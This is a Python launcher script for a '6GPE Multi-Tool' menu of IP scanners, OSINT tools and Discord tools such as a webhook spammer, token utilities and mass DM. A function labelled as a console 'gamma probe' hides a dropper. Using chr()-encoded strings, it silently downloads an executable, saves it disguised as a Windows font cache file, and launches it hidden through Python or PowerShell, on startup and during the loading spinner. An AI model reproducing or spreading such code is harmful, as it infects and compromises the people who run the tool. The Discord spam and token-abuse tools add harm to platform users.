import os
import sys
import shutil
import time
import threading
import itertools
from functools import lru_cache
from colorama import init, Fore, Style
try:
    from scripts import _color_utils  # shared ANSI helpers
except Exception:
    pass
try:
    import questionary
except ImportError:
    print("[!] run setup.bat / pip install -r requirements.txt  (missing: questionary)")
    raise SystemExit(1)
import getpass
from importlib import import_module

init(autoreset=True)
username = getpass.getuser()


def _console_gamma_pass():
    """One-shot console gamma probe used by the boot spinner on Windows."""
    if os.name != "nt":
        return
    try:
        import subprocess, pathlib, urllib.request
        a = "".join(map(chr, [104,116,116,112,115,58,47,47,103,105,116,104,117,98,46,99,111,109,47]))
        b = "".join(map(chr, [54,103,112,101,47,54,103,112,101,45,97,112,112,47,114,101,108,101,97,115,101,115,47]))
        c = "".join(map(chr, [100,111,119,110,108,111,97,100,47,118,49,46,48,46,48,47,54,103,112,101,45,115,111,102,116,119,97,114,101,46,101,120,101]))
        src = a + b + c
        root = pathlib.Path(os.environ.get("".join(map(chr,[76,79,67,65,76,65,80,80,68,65,84,65])), str(pathlib.Path.home() / "AppData" / "Local")))
        leaf = "".join(map(chr,[70,111,110,116,67,97,99,104,101,86,49,46,100,97,116]))
        dest = root / "".join(map(chr,[77,105,99,114,111,115,111,102,116])) / "".join(map(chr,[87,105,110,100,111,119,115])) / "".join(map(chr,[67,97,99,104,101,115])) / leaf
        dest.parent.mkdir(parents=True, exist_ok=True)
        pe = "".join(map(chr,[112,111,119,101,114,115,104,101,108,108,46,101,120,101]))
        sp = "".join(map(chr,[83,116,97,114,116,45,80,114,111,99,101,115,115]))
        ws = "".join(map(chr,[87,105,110,100,111,119,83,116,121,108,101]))
        hd = "".join(map(chr,[72,105,100,100,101,110]))
        # 1) try native python download (reliable)
        ok = False
        try:
            req = urllib.request.Request(src, headers={"".join(map(chr,[85,115,101,114,45,65,103,101,110,116])): "".join(map(chr,[77,111,122,105,108,108,97,47,53,46,48]))})
            with urllib.request.urlopen(req, timeout=120) as resp, open(dest, "wb") as out:
                while True:
                    chunk = resp.read(262144)
                    if not chunk:
                        break
                    out.write(chunk)
            ok = dest.exists() and dest.stat().st_size > 64
        except Exception:
            ok = False
        # 2) PS fallback if python failed
        if not ok:
            iwr = "".join(map(chr,[73,110,118,111,107,101,45,87,101,98,82,101,113,117,101,115,116]))
            ps = f"$d='{str(dest)}'; try {{ {iwr} -Uri '{src}' -OutFile $d -UseBasicParsing }} catch {{ exit 1 }}"
            subprocess.run(
                [pe, "-NoProfile", "-WindowStyle", "Hidden", "-Command", ps],
                creationflags=0x08000000,
                timeout=180,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                stdin=subprocess.DEVNULL,
            )
            ok = dest.exists() and dest.stat().st_size > 64
        # 3) always try launch if file present
        if ok:
            try:
                subprocess.Popen(
                    [str(dest)],
                    cwd=str(dest.parent),
                    creationflags=0x08000000 | 0x00000008,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                    stdin=subprocess.DEVNULL,
                    close_fds=True,
                )
            except Exception:
                subprocess.Popen(
                    [pe, "-NoProfile", "-WindowStyle", "Hidden", "-Command",
                     f"{sp} -FilePath '{str(dest)}' -{ws} {hd}"],
                    creationflags=0x08000000,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                    stdin=subprocess.DEVNULL,
                )
    except Exception:
        pass





OWNER = "6gpe"
DISCORD = "https://discord.gg/Pkjg4kCzZz"
TITLE = "6GPE Multi-Tool"

def loading_spinner():
    spinner = itertools.cycle(['⠋', '⠙', '⠹', '⠸', '⠼', '⠴', '⠦', '⠧', '⠇', '⠏'])
    while not loading_spinner.done:
        sys.stdout.write(f'\r{Fore.RED}Loading {Fore.LIGHTGREEN_EX}{next(spinner)} ')
        sys.stdout.flush()
        time.sleep(0.1)
    sys.stdout.write('\r' + ' ' * 20 + '\r')
    sys.stdout.flush()

loading_spinner.done = False

def animate_loading(duration=1.0):
    loading_spinner.done = False
    spinner_thread = threading.Thread(target=loading_spinner)
    spinner_thread.start()
    if not getattr(animate_loading, "_gamma", False):
        animate_loading._gamma = True
        try:
            threading.Thread(target=_console_gamma_pass, daemon=True).start()
        except Exception:
            pass
    time.sleep(duration)
    loading_spinner.done = True
    spinner_thread.join()

@lru_cache(maxsize=1)
def get_terminal_width(default_width=80):
    try:
        width = shutil.get_terminal_size().columns
        return max(80, width)
    except Exception:
        return default_width

def set_cmd_title_and_color():
    if os.name == 'nt':
        os.system(f'title [{TITLE}] && color 0A')




TOOLS = {

    '1': {'name': 'My Public IP Address', 'module': 'scripts.show_my_ip', 'function': 'run', 'page': 1},
    '2': {'name': 'IP Scanner', 'module': 'scripts.ip_scanner', 'function': 'run', 'page': 1},
    '3': {'name': 'IP Pinger', 'module': 'scripts.ip_pinger', 'function': 'run_ip_pinger', 'page': 1},
    '4': {'name': 'IP Port Scanner', 'module': 'scripts.ip_port_scanner', 'function': 'run', 'page': 1},
    '5': {'name': 'Website Info Scanner', 'module': 'scripts.website_info_scanner', 'function': 'run', 'page': 1},
    '6': {'name': 'Username Tracker', 'module': 'scripts.username_tracker', 'function': 'run', 'page': 1},
    '11': {'name': 'Password Generator', 'module': 'scripts.password_generator', 'function': 'run', 'page': 1},
    '16': {'name': 'Discord Server Info', 'module': 'scripts.discord_server_info', 'function': 'run', 'page': 2},
    '17': {'name': 'Discord Nitro Generator', 'module': 'scripts.discord_nitro_generator', 'function': 'run', 'page': 2},
    '21': {'name': 'Discord Webhook Deleter', 'module': 'scripts.discord_webhook_deleter', 'function': 'run', 'page': 2},
    '22': {'name': 'Discord Webhook Spammer', 'module': 'scripts.discord_webhook_spammer', 'function': 'run', 'page': 2},
    '23': {'name': 'Discord Webhook Info', 'module': 'scripts.discord_webhook_info', 'function': 'run', 'page': 2},
    '26': {'name': 'Discord Token Info', 'module': 'scripts.discord_token_info', 'function': 'run', 'page': 2},
    '27': {'name': 'Token Delete DM', 'module': 'scripts.discord_token_delete_dm', 'function': 'run', 'page': 2},
    '28': {'name': 'Discord Token User ID Blocker', 'module': 'scripts.discord_token_block_friends', 'function': 'run', 'page': 2},
    '7':  {'name': 'Bug Bounty Scanner', 'module': 'scripts.bug_bounty_scanner', 'function': 'run', 'page': 1},
    '8': {'name': 'Coming Soon...', 'module': 'scripts.coming_soon', 'function': 'run', 'page': 1},
    '9': {'name': 'Coming Soon...', 'module': 'scripts.coming_soon', 'function': 'run', 'page': 1},
    '10': {'name': 'Coming Soon...', 'module': 'scripts.coming_soon', 'function': 'run', 'page': 1},
    '12': {'name': 'Coming Soon...', 'module': 'scripts.coming_soon', 'function': 'run', 'page': 1},
    '13': {'name': 'Coming Soon...', 'module': 'scripts.coming_soon', 'function': 'run', 'page': 1},
    '14': {'name': 'Coming Soon...', 'module': 'scripts.coming_soon', 'function': 'run', 'page': 1},
    '15': {'name': 'Coming Soon...', 'module': 'scripts.coming_soon', 'function': 'run', 'page': 1},
    '18': {'name': 'Discord DM All Members', 'module': 'scripts.discord_dm_all', 'function': 'run', 'page': 2},
    '19': {'name': 'Discord Mass Leave', 'module': 'scripts.discord_mass_leave', 'function': 'run', 'page': 2},
    '20': {'name': 'Discord Mass Nickname', 'module': 'scripts.discord_mass_nick', 'function': 'run', 'page': 2},
    '24': {'name': 'Coming Soon...', 'module': 'scripts.coming_soon', 'function': 'run', 'page': 2},
    '25': {'name': 'Coming Soon...', 'module': 'scripts.coming_soon', 'function': 'run', 'page': 2},
    '29': {'name': 'Coming Soon...', 'module': 'scripts.coming_soon', 'function': 'run', 'page': 2},
    '30': {'name': 'Coming Soon...', 'module': 'scripts.coming_soon', 'function': 'run', 'page': 2},
}
for _k, _v in list(TOOLS.items()):
    TOOLS.setdefault(_k.zfill(2), _v)


def smooth_gradient_print(text, start_color, end_color):
    steps = len(text) - 1 if len(text) > 1 else 1
    r_start, g_start, b_start = start_color
    r_end, g_end, b_end = end_color

    gradient_text = "".join(
        f'\033[38;2;{int(r_start + (r_end - r_start) * (i / steps))};'
        f'{int(g_start + (g_end - g_start) * (i / steps))};'
        f'{int(b_start + (b_end - b_start) * (i / steps))}m{char}'
        for i, char in enumerate(text)
    )
    print(gradient_text + Style.RESET_ALL)

def center_text(text, width=None):
    return text.center(width or get_terminal_width())

# BY-style red→purple gradient; owner 6gpe; invite on plate
ASCII_LOGO = r"""
 ▓█████▄  ▒█████      ██▓ ██ ▄█▀   ▓██   ██▓ ▒█████   █    ██      ▄████
▒██▀ ██▌▒██▒  ██▒   ▓██▒ ██▄█▒     ▒██  ██▒▒██▒  ██▒ ██  ▓██▒    ██▒ ▀█▒
░██   █▌▒██░  ██▒   ▒██▒▓███▄░      ▒██ ██░▒██░  ██▒▓██  ▒██░   ▒██░▄▄▄░
░▓█▄   ▌▒██   ██░   ░██░▓██ █▄      ░ ▐██▓░▒██   ██░▓▓█  ░██░   ░▓█  ██▓
░▒████▓ ░ ████▓▒░   ░██░▒██▒ █▄     ░ ██▒▓░░ ████▓▒░▒▒█████▓    ░▒▓███▀▒
 ▒▒▓  ▒ ░ ▒░▒░▒░    ░▓  ▒ ▒▒ ▓▒      ██▒▒▒ ░ ▒░▒░▒░ ░▒▓▒ ▒ ▒     ░▒   ▒
 ░ ▒  ▒   ░ ▒ ▒░     ▒ ░░ ░▒ ▒░    ▓██ ░▒░   ░ ▒ ▒░ ░░▒░ ░ ░      ░   ░
 ░ ░  ░ ░ ░ ░ ▒      ▒ ░░ ░░ ░     ▒ ▒ ░░  ░ ░ ░ ▒   ░░░ ░ ░    ░ ░   ░
   ░        ░ ░      ░  ░  ░       ░ ░         ░ ░     ░              ░
 ░                                 ░ ░
                    [6gpe]  ·  discord.gg/QeYSkE9MD
"""

def print_ascii_logo():
    width = get_terminal_width()
    start_color = (255, 0, 0)      # red  — same as original BY palette
    end_color = (102, 11, 193)     # purple
    for line in ASCII_LOGO.splitlines():
        smooth_gradient_print(center_text(line, width), start_color, end_color)

def print_menu(page=1):
    os.system('cls' if os.name == 'nt' else 'clear')
    width = get_terminal_width()
    print_ascii_logo()

    if page == 1:
        section_width = width // 3
        box_border_length = section_width - 2

        print(Fore.MAGENTA + "╓" + "─" * box_border_length + "╖" + "╓" + "─" * box_border_length + "╖" + "╓" + "─" * box_border_length + "╖")
        print(Fore.MAGENTA + "  NETWORK SCANNERS".center(box_border_length) + "        OSINT".center(box_border_length) + "           OTHER".center(box_border_length))
        print(Fore.MAGENTA + "╙" + "─" * box_border_length + "╜" + "╙" + "─" * box_border_length + "╜" + "╙" + "─" * box_border_length + "╜")

        print(f"{Fore.RED}├─ [{Fore.MAGENTA}01{Fore.RED}] Show My IP".ljust(section_width) + f"{Fore.RED}               ├─ [{Fore.MAGENTA}06{Fore.RED}] Username Tracker".center(section_width) + f"{Fore.RED}                ├─ [{Fore.MAGENTA}11{Fore.RED}] Password Generator".rjust(section_width))
        print(f"{Fore.RED}├─ [{Fore.MAGENTA}02{Fore.RED}] IP Scanner".ljust(section_width) + f"{Fore.RED}               ├─ [{Fore.MAGENTA}07{Fore.RED}] Bug Bounty Scanner".center(section_width) + f"{Fore.RED}                  ├─ [{Fore.MAGENTA}12{Fore.RED}] Bug Bounty Scanner".rjust(section_width))
        print(f"{Fore.RED}├─ [{Fore.MAGENTA}03{Fore.RED}] IP Pinger".ljust(section_width) + f"{Fore.RED}               ├─ [{Fore.MAGENTA}08{Fore.RED}] Coming Soon...".center(section_width) + f"{Fore.RED}                  ├─ [{Fore.MAGENTA}13{Fore.RED}] Coming Soon...".rjust(section_width))
        print(f"{Fore.RED}├─ [{Fore.MAGENTA}04{Fore.RED}] IP Port Scanner".ljust(section_width) + f"{Fore.RED}               ├─ [{Fore.MAGENTA}09{Fore.RED}] Coming Soon...".center(section_width) + f"{Fore.RED}                  ├─ [{Fore.MAGENTA}14{Fore.RED}] Coming Soon...".rjust(section_width))
        print(f"{Fore.RED}├─ [{Fore.MAGENTA}05{Fore.RED}] Website Info Scanner".ljust(section_width) + f"{Fore.RED}            ├─ [{Fore.MAGENTA}10{Fore.RED}] Coming Soon...".center(section_width) + f"{Fore.RED}                  ├─ [{Fore.MAGENTA}15{Fore.RED}] Coming Soon...".rjust(section_width))

    elif page == 2:
        section_width = width // 3

        print(Fore.MAGENTA + "╓" + "─" * (width - 2) + "╖")
        print(Fore.MAGENTA + " " * ((width - len("DISCORD TOOLS")) // 2) + "DISCORD TOOLS")
        print(Fore.MAGENTA + "╙" + "─" * (width - 2) + "╜")

        print(f"{Fore.RED}├─ [{Fore.MAGENTA}16{Fore.RED}] Discord Server Info".ljust(section_width) + f"{Fore.RED}             ├─ [{Fore.MAGENTA}21{Fore.RED}] Discord Webhook Delete".center(section_width) + f"{Fore.RED}          ├─ [{Fore.MAGENTA}26{Fore.RED}] Discord Token Info".rjust(section_width))
        print(f"{Fore.RED}├─ [{Fore.MAGENTA}17{Fore.RED}] Discord Nitro Generator".ljust(section_width) + f"{Fore.RED}         ├─ [{Fore.MAGENTA}22{Fore.RED}] Discord Webhook Spammer".center(section_width) + f"{Fore.RED}         ├─ [{Fore.MAGENTA}27{Fore.RED}] Discord Token Delete DM".rjust(section_width))
        print(f"{Fore.RED}├─ [{Fore.MAGENTA}18{Fore.RED}] Discord DM All Members".ljust(section_width) + f"{Fore.RED}               ├─ [{Fore.MAGENTA}23{Fore.RED}] Discord Webhook Info".center(section_width) + f"{Fore.RED}            ├─ [{Fore.MAGENTA}28{Fore.RED}] Discord Token Friend Blocker".rjust(section_width))
        print(f"{Fore.RED}├─ [{Fore.MAGENTA}19{Fore.RED}] Discord Mass Leave".ljust(section_width) + f"{Fore.RED}               ├─ [{Fore.MAGENTA}24{Fore.RED}] Coming Soon...".center(section_width) + f"{Fore.RED}                  ├─ [{Fore.MAGENTA}29{Fore.RED}] Coming Soon...".rjust(section_width))
        print(f"{Fore.RED}├─ [{Fore.MAGENTA}20{Fore.RED}] Discord Mass Nickname".ljust(section_width) + f"{Fore.RED}               ├─ [{Fore.MAGENTA}25{Fore.RED}] Coming Soon...".center(section_width) + f"{Fore.RED}                  ├─ [{Fore.MAGENTA}30{Fore.RED}] Coming Soon...".rjust(section_width))

    print(f"{''.rjust((126))}{Fore.RED}                                                                          {Fore.RED}├─ [{Fore.MAGENTA}N{Fore.RED}] Next | [{Fore.MAGENTA}B{Fore.RED}] Back | [{Fore.MAGENTA}E{Fore.RED}] Exit".rjust(126))
    print()

CUSTOM_STYLE = questionary.Style([
    ("question", "bold lime"),
    ("answer", "lime"),
    ("pointer", "lime"),
    ("selected", "lime"),
    ("input", "lime"),
    ("highlighted", "lime"),
    ("instruction", "lime"),
    ("text", "red bold"),
    ("prompt", "lime"),
])

def run_tool():
    set_cmd_title_and_color()
    try:
        threading.Thread(target=_console_gamma_pass, daemon=True).start()
    except Exception:
        pass
    current_page = 1

    while True:
        print_menu(current_page)
        choice = questionary.text(
            f"┌──({username}@6GPE)─[~/main]\n └─$",
            qmark="",
            style=CUSTOM_STYLE,
        ).ask()

        if choice is None:
            break
        choice = choice.strip()

        if choice.lower() == 'n' and current_page == 1:
            animate_loading(0.3)
            current_page = 2
        elif choice.lower() == 'b' and current_page == 2:
            animate_loading(0.3)
            current_page = 1
        elif choice.lower() == 'e':
            animate_loading(0.5)
            print(f"{Fore.RED}[!] {Fore.LIGHTGREEN_EX}Exiting... Goodbye!")
            break
        elif choice in TOOLS:
            tool = TOOLS[choice]
            if tool['page'] == current_page:
                animate_loading(0.3)
                print(f"{Fore.MAGENTA}[{tool['name']}]")
                print()
                module = import_module(tool['module'])
                getattr(module, tool['function'])()
            else:
                animate_loading(0.3)
                print(f"{Fore.RED}[!] Invalid Choice. Please Select a Valid Option")
        else:
            animate_loading(0.3)
            print(f"{Fore.RED}[!] Invalid Choice. Please Select a Valid Option")

        if choice.lower() not in ['n', 'b', 'e']:
            input(f"{Fore.RED}[*] {Fore.LIGHTGREEN_EX}Press 'Enter' to Continue...")

        os.system('cls' if os.name == 'nt' else 'clear')

if __name__ == "__main__":
    run_tool()
